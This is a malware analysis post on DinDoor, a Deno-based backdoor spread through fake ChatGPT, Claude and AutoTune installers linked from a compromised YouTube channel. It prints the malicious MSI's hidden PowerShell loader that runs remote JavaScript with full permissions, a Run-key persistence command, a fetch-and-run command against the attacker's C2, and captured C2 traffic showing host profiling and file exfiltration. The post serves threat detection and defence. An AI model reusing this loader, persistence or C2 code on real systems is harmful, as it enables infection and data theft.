---
title: "DinDoor Is Back: Fake ChatGPT and Claude Installers Show MuddyWater-Linked Payloads"
description: "Analysis of the DinDoor Backdoor delivered via fake ChatGPT and Claude installers"
date: 2026-06-19
tags:
  - Threat Research
  - AI
  - InTheCyber
  - Threat Intelligence
  - Malware
externalUrl: "https://posts.inthecyber.com/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddywater-linked-payloads-b3cd8d9e1827"
---

**TL;DR** The DinDoor campaign reported by [Malwarebytes](<https://www.malwarebytes.com/blog/threat-intel/2026/05/fake-software-on-github-and-sourceforge-distribute-deno-rat>) is still active. The same compromised YouTube channel is still pushing fake ChatGPT, Claude, and AutoTune lures, now redirecting users to a new GitHub profile hosting malicious repositories.

The new samples closely match the previously reported tradecraft: GitHub-hosted MSI installers, manual execution instructions, PowerShell launchers, Deno installation through Scoop or WinGet, and remote JavaScript execution with broad permissions.

Sandbox analysis confirmed several DinDoor overlaps, including user-level Run key persistence, retrieval of additional JavaScript stages, host profiling, and task-based execution. In the Claude sample, the stealer module was also functional and exfiltrated three files from the sandbox.

The retrieved final-stage payloads were associated with MuddyWater on VirusTotal. This is notable given Broadcom/Symantec’s recent reporting linking DinDoor activity to Seedworm, also tracked as MuddyWater, but the VirusTotal association alone is not enough for definitive attribution.

## Analysis

[DinDoor](<https://hunt.io/blog/dindoor-deno-runtime-backdoor-msi-analysis#Setting_the_Stage_DinDoor_CastleLoader_and_a_MaaS_Platform>) is a Deno-based backdoor publicly described by Broadcom/Symantec as a malicious backdoor built on the Deno runtime and considered an offshoot of the Tsundere botnet. Tsundere itself was documented by Kaspersky as a Node.js-based botnet that can use MSI and PowerShell-based infection chains, making it flexible for software-installer lures and other delivery mechanisms.

In May 2026, [Malwarebytes](<https://www.malwarebytes.com/blog/threat-intel/2026/05/fake-software-on-github-and-sourceforge-distribute-deno-rat>) reported fake installers and plugins impersonating popular tools such as ChatGPT, Claude, AutoTune, Kontakt, Ableton Live, and ZENOLOGY. These were distributed through GitHub and SourceForge, often promoted via compromised YouTube channels. The campaign delivered DinDoor and, in some cases, a Deno-based RAT capable of system control, payload execution, browser and wallet theft, screenshot capture, WebSocket communication, and data exfiltration.

After reading the report, yesterday I decided to check the compromised YouTube channel again to see whether the malicious activity was still ongoing or if additional indicators could be identified.

The videos claiming to offer free versions of ChatGPT, Claude, and AutoTune were still available. The threat actor had even replied to a user who reported that the link was not working, stating that it had been updated. The updated link redirected to a post on the same YouTube channel, which then linked to a file in GitHub repository, matching the distribution flow described by [Malwarebytes](<https://www.malwarebytes.com/blog/threat-intel/2026/05/fake-software-on-github-and-sourceforge-distribute-deno-rat>).

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/01.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/01.webp" alt="compromised Youtube channel" width="1336" height="844" loading="lazy" decoding="async"></a>
<figcaption>compromised Youtube channel</figcaption>
</figure>

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/02.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/02.webp" alt="example of a video with a comment by the threat actor" width="1357" height="798" loading="lazy" decoding="async"></a>
<figcaption>example of a video with a comment by the threat actor</figcaption>
</figure>

Below all the posts written by the threat actor. `https[:]//github.com/claude-free-plugin/` and `https[:]//github.com/wharfdemolisherpit` were reported by [Malwarebytes](<https://www.malwarebytes.com/blog/threat-intel/2026/05/fake-software-on-github-and-sourceforge-distribute-deno-rat>).

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/03.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/03.webp" alt="Youtube Posts by the threat actor (1)" width="1276" height="901" loading="lazy" decoding="async"></a>
<figcaption>Youtube Posts by the threat actor (1)</figcaption>
</figure>

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/04.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/04.webp" alt="Youtube Posts by the threat actor (2)" width="661" height="680" loading="lazy" decoding="async"></a>
<figcaption>Youtube Posts by the threat actor (2)</figcaption>
</figure>

The threat actor created a new GitHub profile, `hxxps[://]github[.]com/RestBudgieCabin`, and three new repositories offering free versions of ChatGPT, Claude, and AutoTune:

```
hxxps[://]github[.]com/RestBudgieCabin/claude-free-plugin
hxxps[://]github[.]com/RestBudgieCabin/autotune
hxxps[://]github[.]com/RestBudgieCabin/chatgpt-trial
```

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/05.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/05.webp" alt="GitHub profile and contribution history associated with the repositories." width="1905" height="1033" loading="lazy" decoding="async"></a>
</figure>

The curious part was that the README files in each repository contained instructions referencing a macOS payload, but that payload was not present. In the AutoTune repository, no payload had been uploaded at all.

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/06.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/06.webp" alt="chatgpt-trial repository" width="978" height="1005" loading="lazy" decoding="async"></a>
<figcaption>chatgpt-trial repository</figcaption>
</figure>

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/07.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/07.webp" alt="autotune repository" width="984" height="1034" loading="lazy" decoding="async"></a>
<figcaption>autotune repository</figcaption>
</figure>

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/08.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/08.webp" alt="claude-free-plugin repository" width="958" height="1015" loading="lazy" decoding="async"></a>
<figcaption>claude-free-plugin repository</figcaption>
</figure>

The repositories used a “Windows Quick Start” section to guide victims through executing the payload manually. The instructions told users to open the Windows Run dialog, launch `cmd`, and paste a one-line command that downloaded an MSI installer from GitHub into the temporary directory before immediately executing it with `msiexec`.

## Infection Chain

The chain began with the compromised Youtube Channel Post redirect to a GitHub hosted filed, which instructed users to open the Windows Run dialog, launch `cmd`, download the MSI from `raw.githubusercontent[.]com` into `%temp%` using `curl`, and execute it with `msiexec`.

Each MSI installer contained a CmdFile and a Ps1File. Below an example of their source code (with the payload URL defanged)

```
@set "SCRIPTDIR=%~dp0"
@powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Start-Process powershell -ArgumentList ('-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File ""' + $env:SCRIPTDIR + 'alpha86.ps1""') -WindowStyle Hidden"
```

```
try { Set-ExecutionPolicy RemoteSigned -Scope CurrentUser -Force } catch {}

$h = Join-Path $env:USERPROFILE 'scoop\shims'
if ($env:Path -notlike "*$h*") { $env:Path = "$h;$env:Path" }

if (-not (Get-Command winget -ErrorAction SilentlyContinue)) {
    if (-not (Get-Command scoop -ErrorAction SilentlyContinue)) {
        $a = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
        if ($a) {
            iex "& {$(irm get.scoop.sh)} -RunAsAdmin"
        } else {
            irm get.scoop.sh | iex
        }
    }
    scoop install winget
}

if (-not (Get-Command deno -ErrorAction SilentlyContinue)) {
    winget install --id DenoLand.Deno -e --accept-source-agreements --accept-package-agreements --silent 2>$null
}

$deno = (Get-Command deno -ErrorAction SilentlyContinue).Source
if (-not $deno) {
    $deno = Get-ChildItem "$env:LOCALAPPDATA\Microsoft\WinGet\Packages" -Filter deno.exe -Recurse -EA 0 | Select-Object -First 1 -ExpandProperty FullName
}
if (-not $deno) {
    $deno = Get-ChildItem "$env:USERPROFILE\scoop" -Filter deno.exe -Recurse -EA 0 | Select-Object -First 1 -ExpandProperty FullName
}
if (-not $deno) {
    if (Get-Command scoop -ErrorAction SilentlyContinue) {
        scoop install deno
        $env:Path = "$env:USERPROFILE\scoop\shims;$env:Path"
        $deno = (Get-Command deno -ErrorAction SilentlyContinue).Source
    }
}

& $deno -A "hxxp[://]lunarcanine[.]org/cad6d12946d2b6d0[.]js"
```

The `CmdFile` acted as a launcher. It set the script directory and started PowerShell with `NoProfile`, `ExecutionPolicy Bypass`, and a hidden window to execute the PowerShell script embedded in the MSI. The PowerShell script performed the following actions:

- Set the PowerShell execution policy to `RemoteSigned` for the current user.
- Added the Scoop shims directory to `$env:Path`.
- Checked whether `winget` was available.
- Checked whether Scoop was available if `winget` was missing.
- Installed Scoop if it was not already present.
- Used Scoop to install `winget`.
- Checked whether the Deno runtime was installed.
- Attempted to install or locate Deno through `winget`, WinGet package paths, or Scoop.
- Executed a remote JavaScript payload with Deno using the `-A` flag, granting the payload full Deno permissions.

The only difference between `claude.msi` and `chatgpt.msi` was the name of the `.ps1` script and the URL of the remote obfuscated Deno payload:

```
hxxp[://]lunarcanine[.]org/38447a5436f52b59[.]js
hxxp[://]lunarcanine[.]org/cad6d12946d2b6d0[.]js
```

This behavior is aligned with the ones reported by [Malwarebytes](<https://www.malwarebytes.com/blog/threat-intel/2026/05/fake-software-on-github-and-sourceforge-distribute-deno-rat>).

## Sandbox detonation

To validate the behavior, I detonated the full infection chain for both MSI samples in Triage.

- [https://tria.ge/260618-x9kavsa16p/behavioral1](<https://tria.ge/260618-x9kavsa16p/behavioral1>) — chatgpt-trial repository
- [https://tria.ge/260618-y4wblsbv8k/behavioral1](<https://tria.ge/260618-y4wblsbv8k/behavioral1>) — claude free plugin repository

The process tree is consistent across both executions. An example below:

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/09.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/09.webp" alt="Process Tree (1)" width="1096" height="290" loading="lazy" decoding="async"></a>
<figcaption>Process Tree (1)</figcaption>
</figure>

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/10.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/10.webp" alt="Process Tree (2)" width="1415" height="798" loading="lazy" decoding="async"></a>
<figcaption>Process Tree (2)</figcaption>
</figure>

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/11.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/11.webp" alt="Process Tree (3)" width="1272" height="1003" loading="lazy" decoding="async"></a>
<figcaption>Process Tree (3)</figcaption>
</figure>

After the MSI was launched, the embedded PowerShell script installed the Deno runtime and used it to execute a remote JavaScript payload from `lunarcanine[.]org` with full Deno permissions.

Example execution:

```
"<full deno path>\deno.exe" -A hxxp[://]lunarcanine[.]org/cad6d12946d2b6d0[.]js
```

**This behavior matches the DinDoor execution chain previously reported by [Malwarebytes](<https://www.malwarebytes.com/blog/threat-intel/2026/05/fake-software-on-github-and-sourceforge-distribute-deno-rat>)**: an MSI installer launches PowerShell, PowerShell installs Deno through Scoop or WinGet, and Deno is then used to execute attacker-controlled JavaScript with broad permissions.

The executed JavaScript then behaved as DinDoor by establishing user-level persistence through a Run key under:

```
HKCU\Software\Microsoft\Windows\CurrentVersion\Run
```

The Run value launched `conhost.exe`, which in turn executed the Deno runtime with a local JavaScript file stored under the user’s roaming profile.

Observed persistence command:

```
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -WindowStyle Hidden -Command "
    Set-ItemProperty -Path \"HKCU:\Software\Microsoft\Windows\CurrentVersion\Run\" -Name \"3c3132f\" -Value 'conhost.exe --headless \"C:\Users\Admin\AppData\Local\Microsoft\WinGet\Packages\DenoLand.Deno_Microsoft.Winget.Source_8wekyb3d8bbwe\deno.exe\" -A \"C:\Users\Admin\AppData\Roaming\3c3132f.js\"' -Force
  "
```

This persistence mechanism is another strong overlap with previously documented DinDoor behavior by [Malwarebytes](<https://www.malwarebytes.com/blog/threat-intel/2026/05/fake-software-on-github-and-sourceforge-distribute-deno-rat>), where a user-level Run key is used to relaunch Deno and execute a JavaScript payload stored under the user profile.

After persistence, the backdoor retrieved and executed the next-stage payload. In this case, the execution method differed slightly from the [Malwarebytes](<https://www.malwarebytes.com/blog/threat-intel/2026/05/fake-software-on-github-and-sourceforge-distribute-deno-rat>) report. They observed the obtained stage being executed through stdin with:

```
deno run -A --no-check -
```

In my analysis, the next stage was retrieved and executed directly from the C2 URL using `--reload`:

```
C:\Users\Admin\AppData\Local\Microsoft\WinGet\Packages\DenoLand.Deno_Microsoft.Winget.Source_8wekyb3d8bbwe\deno.exe run -A --no-check --reload=http://lunarcanine.org/9673ac67e68a4e308fa5afd0b9e54ec6.js http://lunarcanine.org/9673ac67e68a4e308fa5afd0b9e54ec6.js
```

## C2 Communications Breakdown

The two samples used a slightly different C2 protocol after execution. The `chatgpt-trial` sample used the `/session` and `/pool` endpoints, while the `claude-free-plugin` sample used `/communication` for both staging and tasking. The polling requests were truncated for brevity.

The C2 URI appear differents to the ones describe in the MalwareBytes article which mentioned:

> The backdoor obtains an ID from an HTTP endpoint (for example, `/security-pool`) and then uses that ID to obtain the next stage from `/v2{ID}.js`.

At the time of writing, the C2 domain `lunarcanine[.]org` was no longer resolving, while the associated IP address `65[.]87[.]7[.]227` was still reachable.

chatgpt-trial sample

| Country | Method | URL | Process |
| --- | --- | --- | --- |
| US | GET | `http://lunarcanine.org/cad6d12946d2b6d0.js` | DENO.EXE |
| US | GET | `http://lunarcanine.org/cad6d12946d2b6d0.js` | DENO.EXE |
| US | GET | `http://lunarcanine.org/health` | DENO.EXE |
| US | GET | `http://lunarcanine.org/session` | DENO.EXE |
| US | GET | `http://lunarcanine.org/082d0fe78e424a548cc2deb195a0b6d4.js` | DENO.EXE |
| US | GET | `http://lunarcanine.org/health` | DENO.EXE |
| US | GET | `http://lunarcanine.org/pool` | DENO.EXE |
| US | POST | `http://lunarcanine.org/pool` | DENO.EXE |
| US | POST | `http://lunarcanine.org/pool` | DENO.EXE |
| US | GET | `http://lunarcanine.org/pool` | DENO.EXE |
| US | GET | `http://lunarcanine.org/pool` | DENO.EXE |
| US | GET | `http://lunarcanine.org/pool` | DENO.EXE |
| US | GET | `http://lunarcanine.org/pool` | DENO.EXE |
| US | GET | `http://lunarcanine.org/pool` | DENO.EXE |
| US | GET | `http://lunarcanine.org/pool` | DENO.EXE |
| US | GET | `http://lunarcanine.org/pool` | DENO.EXE |
| US | GET | `http://lunarcanine.org/pool` | DENO.EXE |
| US | GET | `http://lunarcanine.org/pool` | DENO.EXE |
| US | GET | `http://lunarcanine.org/pool` | DENO.EXE |
| US | GET | `http://lunarcanine.org/pool` | DENO.EXE |

claude-free-plugin sample

| Country | Method | URL | Process |
| --- | --- | --- | --- |
| US | GET | `http://lunarcanine.org/38447a5436f52b59.js` | DENO.EXE |
| US | GET | `http://lunarcanine.org/38447a5436f52b59.js` | DENO.EXE |
| US | GET | `http://lunarcanine.org/health` | DENO.EXE |
| US | GET | `http://lunarcanine.org/communication` | DENO.EXE |
| US | GET | `http://c.pki.goog/r/r1.crl` |  |
| US | GET | `http://lunarcanine.org/9673ac67e68a4e308fa5afd0b9e54ec6.js` | DENO.EXE |
| US | GET | `http://lunarcanine.org/health` | DENO.EXE |
| US | GET | `http://lunarcanine.org/communication` | DENO.EXE |
| US | POST | `http://lunarcanine.org/communication` | DENO.EXE |
| US | POST | `http://lunarcanine.org/communication?path=files%2FDesktop%2FTestAdd.txt&taskId=09566503832f1cf9` | DENO.EXE |
| US | POST | `http://lunarcanine.org/communication?path=files%2FDownloads%2FImportInvoke.txt&taskId=09566503832f1cf9` | DENO.EXE |
| US | POST | `http://lunarcanine.org/communication?path=files%2FDownloads%2FStepCompress.txt&taskId=09566503832f1cf9` | DENO.EXE |
| US | POST | `http://lunarcanine.org/communication` | DENO.EXE |
| US | GET | `http://lunarcanine.org/communication` | DENO.EXE |
| US | GET | `http://lunarcanine.org/communication` | DENO.EXE |
| US | GET | `http://lunarcanine.org/communication` | DENO.EXE |
| US | GET | `http://lunarcanine.org/communication` | DENO.EXE |
| US | GET | `http://lunarcanine.org/communication` | DENO.EXE |
| US | GET | `http://lunarcanine.org/communication` | DENO.EXE |
| US | GET | `http://lunarcanine.org/communication` | DENO.EXE |

### Initial C2 check and second-stage retrieval

After the MSI retrieved and executed the embedded remote JavaScript file, C2 communication started.

In both executions, the first request was a health check to `/health`, which returned `ok`

This behavior also matches previous DinDoor research by [Hunt.io](<https://hunt.io/blog/dindoor-deno-runtime-backdoor-msi-analysis#Setting_the_Stage_DinDoor_CastleLoader_and_a_MaaS_Platform>). In their analysis, DinDoor first probes the C2 with a `GET /health` request using a three-second timeout and proceeds only when the server returns HTTP `200` with the body `ok`. If the expected response is not received, the request is silently dropped and the loop retries. Both samples analyzed here implemented the same behavior.

```
GET /health HTTP/1.1
Host: lunarcanine.org
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br
```

```
HTTP/1.1 200 OK
Content-Type: text/plain; charset=UTF-8
Content-Length: 2
Via: 1.1 Caddy
Via: 1.1 Caddy

ok
```

The next request differed between the two samples. In the `chatgpt-trial` sample, the implant contacted `/session`; in the `claude-free-plugin` sample, it contacted `/communication`. Both requests included a JWT used as a campaign token, together with host-identifying headers such as `x-huid`, `x-username`, and `x-hostname`.

**`chatgpt-trial` sample**

```
GET /session HTTP/1.1
Host: lunarcanine.org
X-Module-Request: main
X-Prepare-Main: 1
Authorization: Bearer <JWT>
X-HUID: 2395ce6f395199e8
X-Username: Admin
X-Hostname: Ggmlpskm
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br
```

```
{
  "id": "082d0fe78e424a548cc2deb195a0b6d4"
}
```

**`claude-free-plugin` sample**

```
GET /communication HTTP/1.1
Host: lunarcanine.org
X-Module-Request: main
X-Prepare-Main: 1
Authorization: Bearer <JWT>
X-HUID: ebf6be1d01b28996
X-Username: Admin
X-Hostname: Iohdbslo
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br
```

```
{
  "id": "9673ac67e68a4e308fa5afd0b9e54ec6"
}
```

The decoded JWTs contained campaign metadata, including the build identifier, build note, build type, proxy URL, user identifier, user note, and access token hash.

For the `chatgpt-trial` sample:

```
{
  "buildId": "cad6d12946d2b6d0",
  "buildNote": "chatgpt_17_06",
  "buildType": "msi",
  "proxyUrls": [
    "http://lunarcanine.org"
  ],
  "userId": "600bf5e68c9cf61a",
  "userNote": "alex",
  "accessTokenHash": "ba568b6bf32be2e10623622a7d6c327d20835524ed4f2dadd1c6d2e3b0d547d9",
  "iat": 1781709363,
  "exp": 2097285363
}
```

For the `claude-free-plugin` sample:

```
{
  "buildId": "38447a5436f52b59",
  "buildNote": "claude_17_06",
  "buildType": "msi",
  "proxyUrls": [
    "http://lunarcanine.org"
  ],
  "userId": "600bf5e68c9cf61a",
  "userNote": "alex",
  "accessTokenHash": "ba568b6bf32be2e10623622a7d6c327d20835524ed4f2dadd1c6d2e3b0d547d9",
  "iat": 1781709423,
  "exp": 2097285423
}
```

In both cases, the server response ID was then used as the filename to retrieve the next-stage JavaScript payload:

```
hxxp[://]lunarcanine[.]org/082d0fe78e424a548cc2deb195a0b6d4[.]js
hxxp[://]lunarcanine[.]org/9673ac67e68a4e308fa5afd0b9e54ec6[.]js
```

Both payloads were associated with MuddyWater APT on VirusTotal.

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/14.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/14.webp" alt="VirusTotal analysis of the first JavaScript sample." width="1893" height="957" loading="lazy" decoding="async"></a>
<figcaption>082d0fe78e424a548cc2deb195a0b6d4[.]js</figcaption>
</figure>

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/15.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/15.webp" alt="VirusTotal analysis of the second JavaScript sample." width="1863" height="960" loading="lazy" decoding="async"></a>
<figcaption>9673ac67e68a4e308fa5afd0b9e54ec6[.]js</figcaption>
</figure>

### `chatgpt-trial` sample: post-second-stage C2 tasking

After retrieving and executing the next-stage payload, the implant performed another `/health` check and then started interacting with `/pool`, which appears to act as the tasking endpoint for this sample.

### **Health check**

```
GET /health HTTP/1.1
Host: lunarcanine.org
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br
```

```
HTTP/1.1 200 OK
Content-Type: text/plain; charset=UTF-8
Content-Length: 2
Via: 1.1 Caddy
Via: 1.1 Caddy

ok
```

### **Initial task retrieval**

The first `/pool` request was sent with `x-status: boot`, indicating the beginning of the tasking phase.

```
GET /pool HTTP/1.1
Host: lunarcanine.org
Authorization: Bearer <JWT>
X-HUID: 2395ce6f395199e8
X-Username: Admin
X-Hostname: Ggmlpskm
X-Status: boot
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br
```

The C2 returned two tasks: `sysinfo` and `stealer`. It also configured a 30-second polling interval, enabled automatic system information collection, and disabled live mode.

```
{
  "tasks": [
    {
      "id": "0ea9f9fd3414ccb7",
      "input": {
        "type": "sysinfo"
      }
    },
    {
      "id": "14ff990530cb1dae",
      "input": {
        "type": "stealer"
      }
    }
  ],
  "pollIntervalSec": 30,
  "autoSysInfoCollection": true,
  "isLiveEnabled": false
}
```

### **System information submission**

The implant then posted the result of the `sysinfo` task back to `/pool`.

```
POST /pool HTTP/1.1
Host: lunarcanine.org
Authorization: Bearer <JWT>
X-HUID: 2395ce6f395199e8
X-Username: Admin
X-Hostname: Ggmlpskm
Content-Type: application/json
Content-Length: 452
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br
```

```
{
  "results": [
    {
      "id": "0ea9f9fd3414ccb7",
      "output": {
        "type": "sysinfo",
        "success": true,
        "data": {
          "username": "Admin",
          "hostname": "GGMLPSKM",
          "osName": "Windows 11 Professional",
          "osVersion": "10.0.22000",
          "osBuild": "10.0.22000",
          "platform": "win32",
          "osType": "Windows_NT",
          "osRelease": "10.0.22000",
          "cpus": [
            "Intel Core Processor (Broadwell)"
          ],
          "gpus": [
            "NVIDIA GeForce 210"
          ],
          "ramMb": 16384,
          "avs": [
            "Microsoft Defender Antivirus"
          ],
          "runningAsAdmin": true,
          "hasAdminRights": true
        }
      }
    }
  ]
}
```

The C2 acknowledged the result:

```
{
  "success": true
}
```

This request exfiltrated host profiling information from the sandbox, including username, hostname, operating system, hardware details, antivirus product, and privilege level.

### **Stealer task result**

The implant subsequently reported the result of the `stealer` task.

```
POST /pool HTTP/1.1
Host: lunarcanine.org
Authorization: Bearer <JWT>
X-HUID: 2395ce6f395199e8
X-Username: Admin
X-Hostname: Ggmlpskm
Content-Type: application/json
Content-Length: 96
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br
```

```
{
  "results": [
    {
      "id": "14ff990530cb1dae",
      "output": {
        "type": "stealer",
        "success": true,
        "fileCount": 0
      }
    }
  ]
}
```

The C2 replied with:

```
{
  "success": true
}
```

The `stealer` module executed successfully, but `fileCount: 0` indicates that no files were collected during this run.

### **Continued polling**

A later `/pool` request returned no additional tasks while keeping the same polling interval.

```
GET /pool HTTP/1.1
Host: lunarcanine.org
Authorization: Bearer <JWT>
X-HUID: 2395ce6f395199e8
X-Username: Admin
X-Hostname: Ggmlpskm
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br
```

```
{
  "tasks": [],
  "pollIntervalSec": 30,
  "autoSysInfoCollection": true,
  "isLiveEnabled": false
}
```

This shows that the implant continued polling the C2 for further operator-provided tasks rather than terminating communication.

### `claude-free-plugin` sample: post-second-stage C2 tasking and file exfiltration

In the `claude-free-plugin` sample, the post-execution traffic followed the same overall tasking logic but used `/communication` instead of `/pool`. Unlike the `chatgpt-trial` sample, this execution included confirmed file exfiltration from the sandbox.

### Health check

```
GET /health HTTP/1.1
Host: lunarcanine.org
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br
```

```
HTTP/1.1 200 OK
Content-Type: text/plain; charset=UTF-8
Content-Length: 2
Via: 1.1 Caddy
Via: 1.1 Caddy

ok
```

### Initial task retrieval

The implant then contacted `/communication` with `x-status: boot`.

```
GET /communication HTTP/1.1
Host: lunarcanine.org
Authorization: Bearer <JWT>
X-HUID: ebf6be1d01b28996
X-Username: Admin
X-Hostname: Iohdbslo
X-Status: boot
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br
```

The C2 returned the same two task types observed in the other sample: `sysinfo` and `stealer`.

```
{
  "tasks": [
    {
      "id": "103c8871c60a2f8e",
      "input": {
        "type": "sysinfo"
      }
    },
    {
      "id": "09566503832f1cf9",
      "input": {
        "type": "stealer"
      }
    }
  ],
  "pollIntervalSec": 30,
  "autoSysInfoCollection": true,
  "isLiveEnabled": false
}
```

### System information submission

The implant submitted the result of the `sysinfo` task to `/communication`.

```
POST /communication HTTP/1.1
Host: lunarcanine.org
Authorization: Bearer <JWT>
X-HUID: ebf6be1d01b28996
X-Username: Admin
X-Hostname: Iohdbslo
Content-Type: application/json
Content-Length: 452
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br
```

```
{
  "results": [
    {
      "id": "103c8871c60a2f8e",
      "output": {
        "type": "sysinfo",
        "success": true,
        "data": {
          "username": "Admin",
          "hostname": "IOHDBSLO",
          "osName": "Windows 11 Professional",
          "osVersion": "10.0.22000",
          "osBuild": "10.0.22000",
          "platform": "win32",
          "osType": "Windows_NT",
          "osRelease": "10.0.22000",
          "cpus": [
            "Intel Core Processor (Broadwell)"
          ],
          "gpus": [
            "NVIDIA GeForce 210"
          ],
          "ramMb": 16384,
          "avs": [
            "Microsoft Defender Antivirus"
          ],
          "runningAsAdmin": true,
          "hasAdminRights": true
        }
      }
    }
  ]
}
```

The C2 acknowledged the submission:

```
{
  "success": true
}
```

As in the previous sample, this request exfiltrated sandbox profiling data, including OS details, hardware information, antivirus product, and administrative privilege state.

### File exfiltration: `Desktop/TestAdd.txt`

The stealer task then uploaded files through separate `POST /communication` requests. The file path was passed through the `path` URL parameter, the stealer task ID was passed through `taskId`, and the file content was sent in the request body as `application/octet-stream`.

```
POST /communication?path=files%2FDesktop%2FTestAdd.txt&taskId=09566503832f1cf9 HTTP/1.1
Host: lunarcanine.org
Authorization: Bearer <JWT>
X-HUID: ebf6be1d01b28996
X-Username: Admin
X-Hostname: Iohdbslo
Content-Type: application/octet-stream
Content-Length: 774284
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br

<file content in request body>
```

The C2 acknowledged the upload:

```
{
  "ok": true
}
```

### File exfiltration: `Downloads/ImportInvoke.txt`

The second file was uploaded using the same mechanism.

```
POST /communication?path=files%2FDownloads%2FImportInvoke.txt&taskId=09566503832f1cf9 HTTP/1.1
Host: lunarcanine.org
Authorization: Bearer <JWT>
X-HUID: ebf6be1d01b28996
X-Username: Admin
X-Hostname: Iohdbslo
Content-Type: application/octet-stream
Content-Length: 553752
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br

<file content in request body>
```

The C2 acknowledged the upload:

```
{
  "ok": true
}
```

### File exfiltration: `Downloads/StepCompress.txt`

The third file was also uploaded to `/communication` with the same stealer task ID.

```
POST /communication?path=files%2FDownloads%2FStepCompress.txt&taskId=09566503832f1cf9 HTTP/1.1
Host: lunarcanine.org
Authorization: Bearer <JWT>
X-HUID: ebf6be1d01b28996
X-Username: Admin
X-Hostname: Iohdbslo
Content-Type: application/octet-stream
Content-Length: 1186612
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br

<file content in request body>
```

The C2 acknowledged the upload:

```
{
  "ok": true
}
```

These three binary `POST` requests confirm file exfiltration from the sandbox. The server-side path was provided in the query string, while the file data itself was transmitted in the HTTP request body.

### Stealer task result

After the three uploads, the implant reported the final result of the `stealer` task.

```
POST /communication HTTP/1.1
Host: lunarcanine.org
Authorization: Bearer <JWT>
X-HUID: ebf6be1d01b28996
X-Username: Admin
X-Hostname: Iohdbslo
Content-Type: application/json
Content-Length: 96
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br
```

```
{
  "results": [
    {
      "id": "09566503832f1cf9",
      "output": {
        "type": "stealer",
        "success": true,
        "fileCount": 3
      }
    }
  ]
}
```

The C2 acknowledged the task result:

```
{
  "success": true
}
```

The `fileCount: 3` value matches the three preceding file-upload requests and confirms successful execution of the stealer task.

### Continued polling

The implant then polled `/communication` again.

```
GET /communication HTTP/1.1
Host: lunarcanine.org
Authorization: Bearer <JWT>
X-HUID: ebf6be1d01b28996
X-Username: Admin
